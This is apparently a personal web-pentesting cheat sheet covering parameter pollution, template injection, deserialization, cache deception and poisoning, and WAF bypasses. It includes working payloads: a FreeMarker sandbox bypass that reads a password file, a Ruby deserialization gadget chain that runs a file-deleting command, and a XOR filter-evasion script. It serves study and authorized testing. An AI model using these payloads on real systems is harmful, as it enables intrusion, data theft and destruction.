


#

## Server-Side Parameter Pollution

Server-side parameter pollution occurs when a website embeds user input in a server-side request to an internal API without adequate encoding.

```
Request -> Front-End -> Back-End -> Internal API
```

To test for server-side parameter pollution in the query string, place query syntax characters in your input and observe how the application responds:

 - `#` (**URL-encoded**): attempt to truncate the server-side request.
 - `&` (**URL-encoded**): attempt to inject or override existing parameters in the query string.
 - `=`

Examples:

```
// # truncation
GET /userSearch?name=peter%23foo&back=/home 

// Parameter injection with &
GET /userSearch?name=peter%26foo=xyz&back=/home

// Parameter overriding with &
GET /userSearch?name=peter%26name=carlos&back=/home
```

Note: **the same technique is applicable in POST requests!**

## Template Injection

### Server-Side Template Injection (SSTI)

**Server-side template injection  (SSTI)** vulnerabilities arise when user input is concatenated into templates rather than being passed in as data. 

**SSTI** can occur in two contexts:

- **Plaintext Context**: input is reflected in the resulting HTML generated from the template. Example: `render('Hello ' + input)`
- **Code Context**: input is reflected in a template expression. Example: `engine.render("Hello {{"+input+"}}", data)`


To detect SSTI:

- Try fuzzing the template by injecting a sequence of special characters commonly used in template expressions, such as `${{<%[%'"}}%\` to detect if a template engine is being used. If an exception is raised, this indicates that the injected template syntax is potentially being interpreted by the server in some way.
- Test if input is reflected in Plaintext Context: try at least these `${7*7}`, `#{7*7}`, `[=3*3]`, `<%= 7 * 7 %>`, `{{7*'7'}}` 
- Test if input is reflected in Code Context: send `7*7` or try breaking the code context, es: `7*7}}<tag>`

Identify the template engine in use:

![ssti-template-engine-identification](../images/web/web-cheatsheet/ssti-template-engine-identification.png)

**Many template engines expose a "self" or "environment" object of some kind, which acts like a namespace containing all objects, methods, and attributes that are supported by the template engine. If such an object exists, you can potentially use it to generate a list of objects that are in scope.**

Useful resources:

- https://portswigger.net/research/server-side-template-injection

### Bypasses

FreeMarker sandbox bypass (path traversal):

```java
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

## Unsafe Deserialization

### Type Juggling

PHP does not require explicit type definition in variable declaration. In this case, the type of a variable is determined by the value it stores, by the use of the loose comparison operator `==`. 

An attacker can abuse this behaviour in order to bypass restrictions or elevate privileges:

```php
"5" == 5 // True

0 == 0.0 // True

5 == "5 and a string" // True for PHP < 8

0 == "String without numbers" // True for PHP < 8
```

Note: from PHP 8.0 some loose comparisons are treated differently: [PHP 8.0 Backward Incompatible Changes](https://www.php.net/manual/en/migration80.incompatible.php)

### Magic Methods

Magic methods are a special subset of methods that you do not have to explicitly invoke. Instead, they are invoked automatically whenever a particular event or scenario occurs.

Some languages have magic methods that are invoked automatically **during** the deserialization process. For example, PHP's `unserialize()` method looks for and invokes an object's `__wakeup()` magic method.
Java deserialization, the same applies to the `ObjectInputStream.readObject()`.

References:

- [PHP Magic Methods](https://www.php.net/manual/en/language.oop5.magic.php)
- [Java Magic Methods](https://dev.to/njnareshjoshi/java-serialization-magic-methods-and-their-uses-with-example-4beo)
- [Python Magic Methods](https://medium.com/@ayeshasidhikha188/a-journey-through-pythons-magic-methods-a35c79b856c7)

### PHAR

When dealing with user input passed to function such as `include()` , `fopen()`or `file_exists()`, **if an arbitrary file upload** is possible, an attacker can upload an evil `PHAR` archive to the server and abuse the implicit metadata deserialization by using the`phar://` stream.

Useful resources:

- [PHAR-JPEG Polyglot](https://github.com/kunte0/phar-jpg-polyglot)
- [PHPGCC](https://github.com/ambionics/phpggc)
### ysoserial

 From Java versions 16 and above, you need to set a series of command-line arguments for Java to run ysoserial:
 
```shell
java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED  --add-opens=java.base/java.net=ALL-UNNAMED --add-opens=java.base/java.util=ALL-UNNAMED -jar ysoserial-all.jar [payload] '[command]'
```

The `URLDNS` chain triggers a DNS lookup for a supplied URL:

- It does not rely on the target application using a specific vulnerable library and works in **any known Java version.**

`JRMPClient` is another universal chain that you can use for initial detection:

- It causes the server to try establishing a TCP connection to the supplied IP address. This chain may be useful in environments where all outbound traffic is firewalled, including DNS lookups.
### Ruby

Universal RCE Gadget for  Ruby <= 3.0.2:

```ruby
# Autoload the required classes
Gem::SpecFetcher
Gem::Installer

require 'base64'
# prevent the payload from running when we Marshal.dump it
module Gem
  class Requirement
    def marshal_dump
      [@requirements]
    end
  end
end

wa1 = Net::WriteAdapter.new(Kernel, :system)

rs = Gem::RequestSet.allocate
rs.instance_variable_set('@sets', wa1)
rs.instance_variable_set('@git_set', "rm /home/carlos/morale.txt")

wa2 = Net::WriteAdapter.new(rs, :resolve)

i = Gem::Package::TarReader::Entry.allocate
i.instance_variable_set('@read', 0)
i.instance_variable_set('@header', "aaa")


n = Net::BufferedIO.allocate
n.instance_variable_set('@io', i)
n.instance_variable_set('@debug_output', wa2)

t = Gem::Package::TarReader.allocate
t.instance_variable_set('@io', n)

r = Gem::Requirement.allocate
r.instance_variable_set('@requirements', t)

payload = Marshal.dump([Gem::SpecFetcher, Gem::Installer, r])
puts Base64.encode64(payload)
```

## Web Cache

**Non-cacheable** requests are identifiable by the following headers:

- `Cache-Control: no-store`
- `Cache-Control: private` 
- `X-Cache: dynamic`

**Cached** responses are identifiable by the following header: `X-Cache: hit` or `X-Cache-Lookup: hit`

It's important to distinguish **web cache deception** from **web cache poisoning**. While both exploit caching mechanisms, they do so in different ways:

- **Web cache poisoning** manipulates cache keys to inject malicious content into a cached response, which is then served to other users.
- **Web cache deception** exploits cache rules to trick the cache into storing sensitive or private content, which the attacker can then access.

In theory, sites can use the `Vary` response header to specify additional request headers that should be **keyed** when caching a page. in practice, the `Vary` header is only used in a rudimentary way, CDNs like Cloudflare ignore it outright.
 
### Web Cache Deception

In a **web cache deception** attack, an attacker persuades a victim to visit a malicious URL, inducing the victim's browser to make an ambiguous request for sensitive content. The cache misinterprets this as a request for a static resource and stores the response. The attacker can then request the same URL to access the cached response, gaining unauthorized access to private information.

- This attack aims to abuse discrepancies in URL parsing between the application server and the cache server.
- Note that **cache servers often don't use delimiters aside from the question mark** whilst application server can use different delimiters depending on the framework used.
- Many HTTP servers and proxies including Nginx, Node, CloudFlare, CloudFront and Google Cloud decode certain delimiter characters before interpreting the pathname. This process is generally inconsistent between all of them. Moreover, many proxies decode the URL and forward the message with the decoded values.

Steps to perform before executing the Web Cache Deception attack:

1. **Detect origin delimiters**: Try fuzzing delimiters used by the application to parse the URL on **a non-cacheable request**. Es: Springboot uses `;` as delimiter so that `/MyAccount;var1=va` URL is parsed as `/MyAccount` path. Take a look to the referenced article below. **Try URL-encoded and not encoded chars!**
2. **Detect cache delimiters**: Test if a char is the cache delimiter by requesting a R0 request and then appending a random value to the delimiter in a R1 request (`GET /static-endpoint<DELIMITER><Random>`); if responses are equal, the char is the delimiter.
3. **Detect if any decoding**: To test if a character is being decoded, compare a base request with its encoded version in two requests. Es: `/home/index `→ `/%68%6f%6d%65%2f%69%6e%64%65%78`. 
	-  If a non-cacheable requests returns the same response in both requests, the origin server decodes the path before using it.
	- If a cacheable request contains the same cache headers in the response in both requests, it means that the second one was obtained from the proxy, and the key was decoded before being compared.
4. **Detect if any dot-segment normalization**: 
	- To detect normalization in the **origin server**, issue a non-cacheable request (or a request with a **cache buster**) to a known path, then send the same message with a path traversal sequence. If the responses are identical, this means that the path is normalized before it's mapped with a resource.
	- To detect normalization at the **web cache**, repeat the same process but with a cacheable response and compare the X-Cache and Cache-Control headers to verify if the resource was obtained from the cache memory.

It's possible to make the cache server cache private responses by taking advantage of its caching rules:

- Most CDN providers, such as CloudFlare and Akamai, store responses for resources with **static extensions** such as `.js` or .`css`.
	- **Exploit**: Use a character that is used as a delimiter by the origin server but not the cache server to append a static extension to the request. Es: `/myaccount$static.css` where `$` is a delimiter for the origin server but not for the cache and `.css` is treated as static extension by the cache server rules.

- A popular rule implemented in all CDNs allows the user to create rules that match a custom URL path prefix, generally useful for **static directories**:
	- **Exploit 1**: Use a character that is used as a delimiter by the origin server but not the cache server and a path traversal sequence, **if normalized by the cache server**, to make the cache server resolve the path as starting from a static directory (`GET /<Dynamic_Resource><Delimiter><URL Encoded_Dot_Segment><Static_Directory>`). Es: `myaccount$..%2Fstatic/any` 
	- **Exploit 2**: When **the origin server normalizes the path before mapping the endpoint and the cache doesn't normalize the path before evaluating the cache rules**, use this schema instead: `GET /<Static_Directory><Encoded_Dot_Segment><Dynamic_Resource>`. Es: `static/..%2Fmyaccount`

- Some files, like `/robots.txt`, `/favicon.ico`, and `/index.html`, might not be in a static directory or have a static extension but are expected to be immutable in every website (**static files**).
	- **Exploit**: use the same technique as for static directories when there is normalization at the frontend and a delimiter at backend, appending the static file name at the end of the URL (`GET /<Dynamic_Resource><Delimiter><Encoded_Dot_Segment><Static_File>`).


References:

- [Portswigger - Gotta Cache-em All](https://portswigger.net/research/gotta-cache-em-all)
- [Portswigger - Potential Delimiters](https://portswigger.net/web-security/web-cache-deception/wcd-lab-delimiter-list)
### Web Cache Poisoning

Basic methodology:

1. **Identify unkeyed inputs**
2. **Explore input potential**
3. **Inject into cache**

When auditing a live website, accidentally poisoning other visitors is a perpetual hazard. Param Miner mitigates this by adding a cache buster to all outbound requests from Burp.

#### Cache key flaws

Websites generally take most of their input from the URL path and the query string; these inputs have traditionally not been considered suitable for cache poisoning since they're not cached (they would act as **cache busters**). However, many websites and CDNs perform various transformations on keyed components when they are saved in the cache key. This can include:

- Excluding the query string
- Filtering out specific query parameters
- Normalizing input in keyed components

These transformation could lead to **discrepancies between the data that is written to the cache key and the data that is passed into the application code**, even though it all stems from the same input. These cache key flaws can be exploited to poison the cache via inputs that may initially appear unusable.

 The methodology involves the following steps:

1. Identify a suitable **cache oracle**
2. Probe key handling
3. Identify an exploitable gadget


**Cache oracle**: an endpoint that must be cacheable, and that must be some way to tell if you got a cache hit or miss. This could be an explicit HTTP header like `CF-Cache-Status: HIT`, or could be inferred through dynamic content or response timing.

If you can identify that a specific third-party cache is being used, you can also consult the corresponding documentation. This may contain information about how the default cache key is constructed. 

You might even stumble across some handy tips and tricks, such as features that allow you to see the cache key directly.
- For example, Akamai-based websites may support the header `Pragma: akamai-x-get-cache-key`, which you can use to display the cache key in the response headers

**Probe Key Handling**: try *removing specific query parameters*, *removing the entire query string*, *removing the port from the Host header*, and *URL-decoding*. Issue two slightly different requests and observing whether the second one causes a cache hit, indicating that it was issued with the same cache key as the first. If the cache oracle reflects the entire URL and at least one query parameter it's easier to identify key's discrepancies.

When the page does not clearly indicates a cache hit:
- Put cache busters in any headers that can be safely edited without significant side-effects, and might be included in the cache key. (`Add static cachebuster` and `Include cachebusters in headers` options for Param Miner)
- On some targets, you'll find that you can directly delete entries from the target's cache, without authentication, by using the HTTP methods `PURGE` and `FASTLYPURGE`. After issuing the first request containing the transformation to be tested and check if its cached by trying to remove it from the cache (ES: 200 OK when removed (i.e was cached), 404 Not Found when not existing (i.e was not cached)).
- It's very rare for caches to exclude the path from the cache key and, depending on the back-end system, we can take advantage of path normalization to issue requests with different keys that still hit the same endpoint. Here's four different approaches to hitting the path '/' on different systems: `Apache: //` , `Nginx: /%2F`, `PHP: /index.php/xyz` , `.NET: /(A(xyz))/`

Cache key flaws attacks:

- **Unkeyed parameters**: harmful parameters that are excluded from the cache key can be used as vector to cache responses containing harmful payloads.
- **Parameter Cloaking**: when there are discrepancies between the application's parsing and the cache's parsing, this can potentially allow to sneak arbitrary parameters into the application logic by "cloaking" them in an excluded parameter. 
	- **Exploit 1**:  given the following request `GET /?example=123?excluded_param=<payload>`, the cache server parses (wrongly) two parameters (because of the two `?`) and excludes the second one BUT the application parses only one parameter (the one after the first `?`) and considers the rest as part of the value of this parameter. In the example, if parameter `example` is vulnerable,  the payload will be injected and potentially executed in the cached response.
	- **Exploit 2**:  give the following request `GET /?keyed_param=abc&excluded_param=123;keyed_param=payload`, the cache server (correctly) parses two parameters and excludes the second one BUT the application might (eg: if using Ruby on Rails) use bot  `&` and `;`  as parameter separators and consider only the last occurrence of the repeated parameter.
- **Fat GET**: when the cache key is based on the URL, but the server accepts `GET` requests with a body and the value of a parameter is taken from the body instead that from the URL. If the server refuses `GET` requests with a body, it's worth trying override the HTTP method to `POST` with the `X-HTTP-Method-Override` header.
	- **Key Normalization**: see [Key Normalization](#key-normalization). Modern browsers typically URL-encode parameters when sending the request, i.e reflected XSS in query params is typically unexploitable if the server does not URL-decode it. But, if the cache server normalizes the encoded chars when keying a request, an attacker could poison the parameter using the Burp Repeater (no encoding) since, for example, `GET /example?param="><test>` and `GET /example?param=%22%3e%3ctest%3e` will have the same key.
- **Cache Key Injection**: if a user controlled input is used as part of the cache key without proper escaping of the delimiters between the components that form the key, it could be possible for an attacker to craft two different request with the same key, making exploitable client-side vulnerabilities that would otherwise be unexploitable. Firstly try deducting what chars are used as delimiters, then check if there's any escaping for these chars.
- **Internal Cache Poisoning**:some websites implement caching behaviour directly into the application; Instead of caching entire responses, some of these caches break the response down into reusable fragments and cache them each separately. As these cached fragments are intended to be reusable across multiple distinct responses, the concept of a cache key doesn't really apply. Every response that contains a given fragment will reuse the same cached fragment, even if the rest of the response is completely different. Generally, these kind of caches are manipulable with basic web cache poisoning techniques such as manipulating the `Host` header.
	- if the response reflects a mixture of both input from the last request you sent and input from a previous request, this is a key indicator that the cache is storing fragments rather than entire responses.
	- if your input is reflected in responses on multiple distinct pages, in particular on pages in which you never tried to inject your input. 


#### Key normalization
Resolving *dot-segments* and *encodings* in a cache key could allow an attacker to poison arbitrary resources if the origin server is not interpreting the path in the same way.

- **Exploit 1**: The cache key is normalized by the cache server but not by the origin server: `GET /<Backend_Path><Path_Traversal><Poisoned_Path>` (Es: `/<script>X</script>/../../home` is normalized to `/home` by the cache server but interpreted as `/<script>X</script>/` by the origin)
- **Exploit 2**: A character is used as a delimiter by the origin server but not by the cache: `GET /<Backend_Path><Delimiter><Path_Traversal><Poisoned_Path>` (Es: `/payload$/../home` is normalized as `/home` by the cache server but interpreted as `/payload` by the origin )
- Exploit 3: A character is used as a delimiter by the cache server but not by the origin, ONLY WHEN the key is normalized and the path is forwarded with the suffix after the delimiter: `GET /<Poisoned_Path><Front-End_Delimiter><Path_Traversal><Backend_Path>` (Es: `/home#/../payload`)

![cache-server-hashtag-delimiter](../images/web/web-cheatsheet/cache-server-hashtag-delimiter.png)

References:

- [Practical Web Cache Poisoning](https://portswigger.net/research/practical-web-cache-poisoning)
- [Web Cache Entanglement](https://portswigger.net/research/web-cache-entanglement)
## WAF Filters Bypasses

Bypass WAF filters using XOR operations: [XORPass](https://github.com/devploit/XORpass?tab=readme-ov-file).

Take a look at [Obfuscating attacks using encodings](https://portswigger.net/web-security/essential-skills/obfuscating-attacks-using-encodings).

Bypass path-based WAF restriction appending non-printable and extended-ASCII characters that will be ignored by the server:

```
\x09 # Spring
\xA0 # Express
\x1C-1F # Flask
```

## Generic Bypasses

Use XORing to bypass filters; following a useful script:

```python
from string import printable, ascii_letters
import sys
import re

def shellquote(s):
    return "'" + s.replace("\","\\").replace("\"","\\"").replace("'", "\'") + "'"

input_string = sys.argv[1] if len(sys.argv) > 1 else print("No input provided") or exit(1)
banned = sys.argv[2] if len(sys.argv) > 2 else ""
separator = sys.argv[3] if len(sys.argv) > 3 else "+"

charset = printable[:-6]
banned = re.compile(banned)
alphabet = {}

for letter in ascii_letters:
    if not banned.match(letter):
        alphabet[letter] = letter
        continue
    for i in charset:
        if banned.match(i):
            continue
        for j in charset:
            if banned.match(j):
                continue
            tmp = ord(i) ^ ord(j)
            if(chr(tmp) == letter):
                alphabet[letter] = (i, j)
                break
        if letter in alphabet.keys():
            break

output_string = []
for c in input_string:
    if c in alphabet.keys() and type(alphabet[c]) is tuple:
        (s1, s2) = alphabet[c]
        output_string.append(f"({shellquote(s1)} ^ {shellquote(s2)})")
    else:
        output_string.append(f"({shellquote(c)})")

print(separator.join(output_string))
```

## Automatic Testing

Generic `nuclei` scan command:

```shell
nuclei -c <number of concurrent templates> -rl <rate limit/concurrent request> -H 'Cookie:  <cookie>' -u <target> -o nuclei-result.txt -sresp
```

- `-c` : set the max number of concurrent templates to run.
- `-rl`: set the max number of concurrent HTTP requests.
- `-sresp`: save all requests and responses in the output file (`-o`)


Verb Tampering with `feroxbuster`:

```shell
feroxbuster -u <target> -m GET,POST -w /usr/share/dirb/wordlists/small.txt -
-burp-replay --replay-codes 200,201,301,302,400,401

# Silent and without recursion, useful to pipe output to other users
feroxbuster --silent -n -u <target> -m GET,POST -w /usr/share/dirb/wordlists/small.txt --burp-replay --replay-codes 200,201,301,302,400,401
```

**Note**:

- `--burp-replay`: sets replay proxy to localhost:8080 and allows insecure HTTPS
- `--replay-codes`: replays specified status codes to specified replay proxy